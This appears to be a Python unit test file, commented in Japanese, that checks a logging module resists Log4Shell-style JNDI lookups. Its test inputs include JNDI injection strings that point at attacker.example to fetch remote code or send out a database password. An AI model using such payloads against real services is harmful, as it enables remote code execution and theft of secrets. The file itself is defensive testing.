import sys
import unittest
from pathlib import Path

sys.path.insert(0, str(Path(__file__).resolve().parent.parent))
from _target import load  # noqa: E402

M = load(__file__)
ENV = {"DB_PASSWORD": "fake-db-pass"}


class FakeNet:
    """外のサーバーの代わり。取りに来た URL を覚え、決まった URL にはプログラム（関数）を返す。"""

    def __init__(self):
        self.calls, self.ran = [], []

    def fetch(self, url: str):
        self.calls.append(url)
        if url == "ldap://attacker.example/a":
            return lambda: self.ran.append("attacker code") or "done"
        return ""


class TestLogLookup(unittest.TestCase):
    def setUp(self):
        self.net = FakeNet()
        self.log = M.Logger(ENV, self.net.fetch)

    def test_normal_log(self):
        self.assertEqual(M.handle_request(self.log, "/", "Mozilla/5.0"), "200 OK")
        self.assertEqual(self.log.lines, ["GET / ua=Mozilla/5.0"])

    def test_jndi_not_fetched(self):  # V16.4.1（ログに書く値を命令として扱わない）
        ua = "${jndi:ldap://attacker.example/a}"
        M.handle_request(self.log, "/", ua)
        self.assertEqual(self.net.calls, [])
        self.assertEqual(self.net.ran, [])
        self.assertEqual(self.log.lines, ["GET / ua=" + ua])

    def test_secret_not_leaked(self):  # V16.4.1（秘密を外に送らせない）
        ua = "${jndi:ldap://attacker.example/${env:DB_PASSWORD}}"
        M.handle_request(self.log, "/", ua)
        self.assertEqual(self.net.calls, [])
        self.assertNotIn("fake-db-pass", "".join(self.log.lines))

    def test_env_in_path(self):
        M.handle_request(self.log, "/${env:DB_PASSWORD}", "Mozilla/5.0")
        self.assertNotIn("fake-db-pass", "".join(self.log.lines))


if __name__ == "__main__":
    unittest.main()
